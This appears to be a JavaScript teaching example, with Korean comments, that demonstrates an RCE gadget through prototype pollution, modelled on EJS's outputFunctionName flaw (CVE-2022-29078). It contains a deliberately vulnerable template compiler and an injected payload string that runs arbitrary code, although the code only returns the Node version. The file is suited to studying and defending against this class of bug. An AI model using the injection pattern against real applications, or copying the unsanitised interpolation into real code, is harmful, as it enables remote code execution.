/**
 * 프로토타입 오염을 통한 템플릿 엔진 RCE 가젯 시연
 * EJS의 outputFunctionName 가젯(CVE-2022-29078)을 단순화한 구현
 *
 * 실행: node examples/part5/5-3/5-3-8-gadget-template-rce.js
 */

// EJS가 템플릿을 컴파일하는 방식의 단순화 버전
function compileTemplate(template, options = {}) {
  let source = 'var __output = "";\n';

  // outputFunctionName 옵션이 있으면 출력 함수를 선언한다
  // EJS는 이 값을 검증 없이 var 선언에 삽입했다
  if (options.outputFunctionName) {
    source += `var ${options.outputFunctionName} = function(s) { __output += s; };\n`;
  }

  source += `__output += \`${template}\`;\n`;
  source += 'return __output;';

  return new Function('data', source);
}

// 정상적인 사용
const render = compileTemplate('Hello, ${data.name}!');
console.log(render({ name: 'Alice' })); // "Hello, Alice!"

// 프로토타입 오염: outputFunctionName에 코드를 주입한다
// var x;return process.version// = function(s) { __output += s; };
// → var x 선언 후, process.version을 반환하고 나머지는 주석 처리
Object.prototype.outputFunctionName = 'x;return process.version//';

const malicious = compileTemplate('Hello!');
console.log(malicious({})); // v24.13.0 등 — 임의 코드 실행 성공

// 정리
delete Object.prototype.outputFunctionName;
